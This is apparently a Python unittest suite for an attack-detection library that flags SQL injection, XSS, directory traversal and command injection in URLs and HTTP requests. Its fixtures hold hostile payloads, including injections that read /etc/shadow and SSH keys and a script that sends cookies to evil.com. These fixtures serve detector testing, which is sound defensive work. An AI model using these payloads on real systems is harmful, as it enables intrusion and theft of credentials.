"""
Test suite for attack detection modules.

This module contains comprehensive tests for all attack detection functionality
including individual detectors and the main detection engine.
"""

import unittest
import sys
import os
from unittest.mock import Mock, patch

# Add src to path
sys.path.insert(0, os.path.join(os.path.dirname(__file__), '../src'))

from attack_detection import AttackDetector, DetectionResult, AttackType, SeverityLevel
from attack_detection.sql_injection import SQLInjectionDetector
from attack_detection.xss import XSSDetector
from attack_detection.directory_traversal import DirectoryTraversalDetector
from attack_detection.command_injection import CommandInjectionDetector


class TestSQLInjectionDetector(unittest.TestCase):
    """Test SQL injection detection functionality."""
    
    def setUp(self):
        """Set up test fixtures."""
        self.detector = SQLInjectionDetector()
    
    def test_basic_sql_injection_detection(self):
        """Test basic SQL injection detection."""
        test_urls = [
            "http://example.com/login?user=admin&pass=' OR 1=1--",
            "http://example.com/search?id=1' UNION SELECT * FROM users--",
            "http://example.com/page?id=' AND 1=2--",
        ]
        
        for url in test_urls:
            with self.subTest(url=url):
                results = self.detector.detect(url)
                self.assertGreater(len(results), 0, f"No SQL injection detected in {url}")
                
                # Check that at least one result has high confidence
                high_confidence = any(r.confidence >= 0.7 for r in results)
                self.assertTrue(high_confidence, f"No high-confidence detection for {url}")
    
    def test_benign_urls(self):
        """Test that benign URLs don't trigger false positives."""
        benign_urls = [
            "http://example.com/search?q=normal query",
            "http://example.com/page?id=123",
            "http://example.com/profile?user=john_doe",
        ]
        
        for url in benign_urls:
            with self.subTest(url=url):
                results = self.detector.detect(url)
                # Should have no high-confidence detections
                high_confidence = any(r.confidence >= 0.8 for r in results)
                self.assertFalse(high_confidence, f"False positive for benign URL: {url}")
    
    def test_url_encoding_detection(self):
        """Test detection of URL-encoded SQL injection."""
        encoded_url = "http://example.com/search?q=%27%20OR%201%3D1--"
        results = self.detector.detect(encoded_url)
        self.assertGreater(len(results), 0, "Failed to detect URL-encoded SQL injection")
    
    def test_detector_configuration(self):
        """Test detector configuration."""
        config = {'confidence_threshold': 0.9, 'case_sensitive': True}
        detector = SQLInjectionDetector(config)
        
        self.assertEqual(detector.confidence_threshold, 0.9)
        self.assertTrue(detector.case_sensitive)
    
    def test_get_stats(self):
        """Test detector statistics."""
        stats = self.detector.get_stats()
        
        self.assertIn('total_patterns', stats)
        self.assertIn('confidence_threshold', stats)
        self.assertIsInstance(stats['total_patterns'], int)


class TestXSSDetector(unittest.TestCase):
    """Test XSS detection functionality."""
    
    def setUp(self):
        """Set up test fixtures."""
        self.detector = XSSDetector()
    
    def test_script_tag_detection(self):
        """Test detection of script tag XSS."""
        xss_urls = [
            "http://example.com/search?q=<script>alert('xss')</script>",
            "http://example.com/comment?msg=<script src='evil.js'></script>",
            "http://example.com/page?content=<ScRiPt>alert(1)</ScRiPt>",
        ]
        
        for url in xss_urls:
            with self.subTest(url=url):
                results = self.detector.detect(url)
                self.assertGreater(len(results), 0, f"No XSS detected in {url}")
    
    def test_event_handler_detection(self):
        """Test detection of event handler XSS."""
        xss_urls = [
            "http://example.com/search?q=<img src=x onerror=alert(1)>",
            "http://example.com/page?name=' onmouseover='alert(1)'",
            "http://example.com/form?input=<body onload=alert('xss')>",
        ]
        
        for url in xss_urls:
            with self.subTest(url=url):
                results = self.detector.detect(url)
                self.assertGreater(len(results), 0, f"No XSS detected in {url}")
    
    def test_javascript_protocol_detection(self):
        """Test detection of javascript: protocol XSS."""
        url = "http://example.com/redirect?url=javascript:alert('xss')"
        results = self.detector.detect(url)
        self.assertGreater(len(results), 0, "Failed to detect javascript: protocol XSS")
    
    def test_dom_based_detection(self):
        """Test DOM-based XSS detection."""
        url = "http://example.com/page#<script>alert('dom-xss')</script>"
        results = self.detector.detect(url)
        
        # Should detect XSS in fragment
        self.assertGreater(len(results), 0, "Failed to detect DOM-based XSS")


class TestDirectoryTraversalDetector(unittest.TestCase):
    """Test directory traversal detection functionality."""
    
    def setUp(self):
        """Set up test fixtures."""
        self.detector = DirectoryTraversalDetector()
    
    def test_basic_traversal_detection(self):
        """Test basic directory traversal detection."""
        traversal_urls = [
            "http://example.com/file?path=../../../etc/passwd",
            "http://example.com/download?file=..\\..\\windows\\system32\\config\\sam",
            "http://example.com/include?page=../../../../boot.ini",
        ]
        
        for url in traversal_urls:
            with self.subTest(url=url):
                results = self.detector.detect(url)
                self.assertGreater(len(results), 0, f"No directory traversal detected in {url}")
    
    def test_encoded_traversal_detection(self):
        """Test detection of encoded directory traversal."""
        encoded_url = "http://example.com/file?path=%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd"
        results = self.detector.detect(encoded_url)
        self.assertGreater(len(results), 0, "Failed to detect encoded directory traversal")
    
    def test_sensitive_file_detection(self):
        """Test detection of attempts to access sensitive files."""
        sensitive_urls = [
            "http://example.com/read?file=etc/passwd",
            "http://example.com/view?document=windows/win.ini",
            "http://example.com/get?path=proc/version",
        ]
        
        for url in sensitive_urls:
            with self.subTest(url=url):
                results = self.detector.detect(url)
                # Should have high confidence for sensitive files
                high_confidence = any(r.confidence >= 0.8 for r in results)
                self.assertTrue(high_confidence or len(results) > 0, 
                              f"Should detect sensitive file access: {url}")


class TestCommandInjectionDetector(unittest.TestCase):
    """Test command injection detection functionality."""
    
    def setUp(self):
        """Set up test fixtures."""
        self.detector = CommandInjectionDetector()
    
    def test_linux_command_injection(self):
        """Test Linux command injection detection."""
        linux_urls = [
            "http://example.com/exec?cmd=whoami;cat /etc/passwd",
            "http://example.com/ping?host=google.com|id",
            "http://example.com/system?command=ls;pwd",
        ]
        
        for url in linux_urls:
            with self.subTest(url=url):
                results = self.detector.detect(url)
                self.assertGreater(len(results), 0, f"No command injection detected in {url}")
    
    def test_windows_command_injection(self):
        """Test Windows command injection detection."""
        windows_urls = [
            "http://example.com/exec?cmd=dir&whoami",
            "http://example.com/system?command=type c:\\windows\\system32\\drivers\\etc\\hosts",
            "http://example.com/run?prog=systeminfo|findstr OS",
        ]
        
        for url in windows_urls:
            with self.subTest(url=url):
                results = self.detector.detect(url)
                self.assertGreater(len(results), 0, f"No command injection detected in {url}")
    
    def test_command_separators(self):
        """Test detection of various command separators."""
        separators = [';', '|', '&', '&&', '||']
        
        for sep in separators:
            url = f"http://example.com/exec?cmd=valid_command{sep}whoami"
            with self.subTest(separator=sep):
                results = self.detector.detect(url)
                self.assertGreater(len(results), 0, f"Failed to detect separator: {sep}")


class TestAttackDetector(unittest.TestCase):
    """Test the main attack detector engine."""
    
    def setUp(self):
        """Set up test fixtures."""
        self.detector = AttackDetector()
    
    def test_comprehensive_detection(self):
        """Test detection across multiple attack types."""
        test_cases = [
            ("http://example.com/login?user=admin&pass=' OR 1=1--", AttackType.SQL_INJECTION),
            ("http://example.com/search?q=<script>alert('xss')</script>", AttackType.XSS),
            ("http://example.com/file?path=../../../etc/passwd", AttackType.DIRECTORY_TRAVERSAL),
            ("http://example.com/exec?cmd=whoami;ls", AttackType.COMMAND_INJECTION),
        ]
        
        for url, expected_type in test_cases:
            with self.subTest(url=url):
                results = self.detector.analyze_url(url)
                self.assertGreater(len(results), 0, f"No attacks detected in {url}")
                
                # Check if expected attack type is detected
                detected_types = [r.attack_type for r in results]
                self.assertIn(expected_type, detected_types, 
                            f"Expected {expected_type} not detected in {url}")
    
    def test_batch_analysis(self):
        """Test batch URL analysis."""
        urls = [
            "http://example.com/normal?q=search",
            "http://example.com/sql?id=' OR 1=1--",
            "http://example.com/xss?msg=<script>alert(1)</script>",
        ]
        
        results = self.detector.analyze_batch(urls)
        
        self.assertEqual(len(results), 3)
        self.assertIn(urls[0], results)
        self.assertIn(urls[1], results)
        self.assertIn(urls[2], results)
        
        # Check that malicious URLs have detections
        self.assertGreater(len(results[urls[1]]), 0, "No SQL injection detected")
        self.assertGreater(len(results[urls[2]]), 0, "No XSS detected")
    
    def test_confidence_threshold(self):
        """Test confidence threshold filtering."""
        config = {'confidence_threshold': 0.9}
        detector = AttackDetector(config)
        
        url = "http://example.com/search?q=possible_injection"
        results = detector.analyze_url(url)
        
        # All results should meet the confidence threshold
        for result in results:
            self.assertGreaterEqual(result.confidence, 0.9)
    
    def test_detector_stats(self):
        """Test detector statistics."""
        stats = self.detector.get_detector_stats()
        
        self.assertIn('enabled_detectors', stats)
        self.assertIn('total_detectors', stats)
        self.assertIn('confidence_threshold', stats)
        self.assertIsInstance(stats['total_detectors'], int)
    
    def test_enable_disable_detectors(self):
        """Test enabling and disabling detectors."""
        # Disable SQL injection detector
        self.detector.disable_detector(AttackType.SQL_INJECTION)
        
        url = "http://example.com/login?user=admin&pass=' OR 1=1--"
        results = self.detector.analyze_url(url)
        
        # Should not detect SQL injection
        sql_detected = any(r.attack_type == AttackType.SQL_INJECTION for r in results)
        self.assertFalse(sql_detected, "SQL injection should be disabled")
        
        # Re-enable and test
        self.detector.enable_detector(AttackType.SQL_INJECTION)
        results = self.detector.analyze_url(url)
        
        sql_detected = any(r.attack_type == AttackType.SQL_INJECTION for r in results)
        self.assertTrue(sql_detected, "SQL injection should be re-enabled")
    
    def test_request_analysis(self):
        """Test analysis of complete HTTP requests."""
        results = self.detector.analyze_request(
            method="POST",
            url="http://example.com/login",
            headers={"Content-Type": "application/x-www-form-urlencoded"},
            body="username=admin&password=' OR 1=1--"
        )
        
        self.assertGreater(len(results), 0, "No attacks detected in request body")
        
        # Should detect SQL injection
        sql_detected = any(r.attack_type == AttackType.SQL_INJECTION for r in results)
        self.assertTrue(sql_detected, "SQL injection not detected in POST body")


class TestDetectionResult(unittest.TestCase):
    """Test DetectionResult data structure."""
    
    def test_result_creation(self):
        """Test creating a detection result."""
        result = DetectionResult(
            attack_type=AttackType.SQL_INJECTION,
            severity=SeverityLevel.HIGH,
            confidence=0.95,
            url="http://example.com/test",
            parameter="id",
            payload="' OR 1=1--",
            description="SQL injection detected",
            evidence="Pattern match: OR clause"
        )
        
        self.assertEqual(result.attack_type, AttackType.SQL_INJECTION)
        self.assertEqual(result.severity, SeverityLevel.HIGH)
        self.assertEqual(result.confidence, 0.95)
        self.assertEqual(result.url, "http://example.com/test")
        self.assertEqual(result.parameter, "id")
        self.assertEqual(result.payload, "' OR 1=1--")
        self.assertIsNotNone(result.timestamp)
        self.assertIsInstance(result.metadata, dict)


class TestDetectionIntegration(unittest.TestCase):
    """Integration tests for the detection system."""
    
    def setUp(self):
        """Set up test fixtures."""
        self.detector = AttackDetector()
    
    def test_multi_attack_url(self):
        """Test URL with multiple attack types."""
        # URL with both SQL injection and XSS
        url = "http://example.com/search?q=' OR 1=1--&msg=<script>alert(1)</script>"
        results = self.detector.analyze_url(url)
        
        self.assertGreater(len(results), 0, "No attacks detected")
        
        # Should detect both SQL injection and XSS
        detected_types = [r.attack_type for r in results]
        self.assertIn(AttackType.SQL_INJECTION, detected_types, "SQL injection not detected")
        self.assertIn(AttackType.XSS, detected_types, "XSS not detected")
    
    def test_real_world_scenarios(self):
        """Test realistic attack scenarios."""
        scenarios = [
            # E-commerce SQL injection
            "http://shop.example.com/products?category=electronics&sort=price' UNION SELECT credit_card FROM users--",
            
            # CMS XSS
            "http://cms.example.com/admin/posts?title=<script>document.location='http://evil.com/steal?cookie='+document.cookie</script>",
            
            # File manager directory traversal
            "http://filemanager.example.com/download?file=../../../home/user/.ssh/id_rsa",
            
            # System administration command injection
            "http://admin.example.com/network?ping_host=127.0.0.1;cat /etc/shadow",
        ]
        
        for url in scenarios:
            with self.subTest(url=url):
                results = self.detector.analyze_url(url)
                self.assertGreater(len(results), 0, f"No attacks detected in realistic scenario: {url}")
                
                # Should have at least one high-confidence detection
                high_confidence = any(r.confidence >= 0.7 for r in results)
                self.assertTrue(high_confidence, f"No high-confidence detection for: {url}")
    
    def test_performance_with_large_batch(self):
        """Test performance with a large batch of URLs."""
        import time
        
        # Generate a large batch of mixed URLs
        urls = []
        for i in range(100):
            if i % 10 == 0:  # 10% malicious
                urls.append(f"http://test{i}.com/search?q=' OR 1=1-- #{i}")
            else:  # 90% benign
                urls.append(f"http://test{i}.com/page?id={i}")
        
        start_time = time.time()
        results = self.detector.analyze_batch(urls)
        end_time = time.time()
        
        duration = end_time - start_time
        urls_per_second = len(urls) / duration
        
        self.assertEqual(len(results), 100, "Not all URLs were processed")
        self.assertGreater(urls_per_second, 10, "Processing rate too slow")
        
        print(f"Processed {len(urls)} URLs in {duration:.3f}s ({urls_per_second:.1f} URLs/sec)")


if __name__ == '__main__':
    # Create test suite
    test_classes = [
        TestSQLInjectionDetector,
        TestXSSDetector,
        TestDirectoryTraversalDetector,
        TestCommandInjectionDetector,
        TestAttackDetector,
        TestDetectionResult,
        TestDetectionIntegration,
    ]
    
    suite = unittest.TestSuite()
    
    for test_class in test_classes:
        tests = unittest.TestLoader().loadTestsFromTestCase(test_class)
        suite.addTests(tests)
    
    # Run tests
    runner = unittest.TextTestRunner(verbosity=2)
    result = runner.run(suite)
    
    # Exit with appropriate code
    sys.exit(0 if result.wasSuccessful() else 1)
